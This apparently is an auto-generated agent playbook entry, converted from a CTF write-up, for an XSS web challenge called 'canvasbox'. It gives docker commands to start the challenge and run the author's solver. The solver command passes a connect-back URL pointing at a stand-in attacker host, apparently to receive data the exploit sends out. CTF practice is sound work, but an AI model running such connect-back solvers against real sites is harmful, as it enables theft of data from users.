---
id: challenge-canvasbox-80f582
name: canvasbox
description: The flag is hidden in the canvas. You cannot access it, even with XSS... Challenge: http://{web.host}:{web.port} Admin bot: http://{bot.host}:{bot.port}
category: web
triggers: [canvasbox, xss, my ctf challenges]
tools: [docker]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-my-ctf-challenges-9cd118bc31cb
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# canvasbox

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-my-ctf-challenges-9cd118bc31cb.json` (`TECH-438022836039FED6`)
**Source validation:** `imported`

## When to use

- canvasbox
- xss
- My CTF Challenges

## Steps

### 1. Usage

Launch a challenge server: Run the author's solver:

```bash
cd challenge
docker compose up
```

### 2. Usage (command 2)

Launch a challenge server: Run the author's solver:

```bash
docker run -it --rm \
    -e BOT_BASE_URL=http://localhost:1337 \
    -e CONNECTBACK_URL=http://attacker.example.com \
    -p 8080:8080 --network=host \
    (docker build -q ./solution)
```

## Placeholders to review

`BOT_BASE_URL`, `CONNECTBACK_URL`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
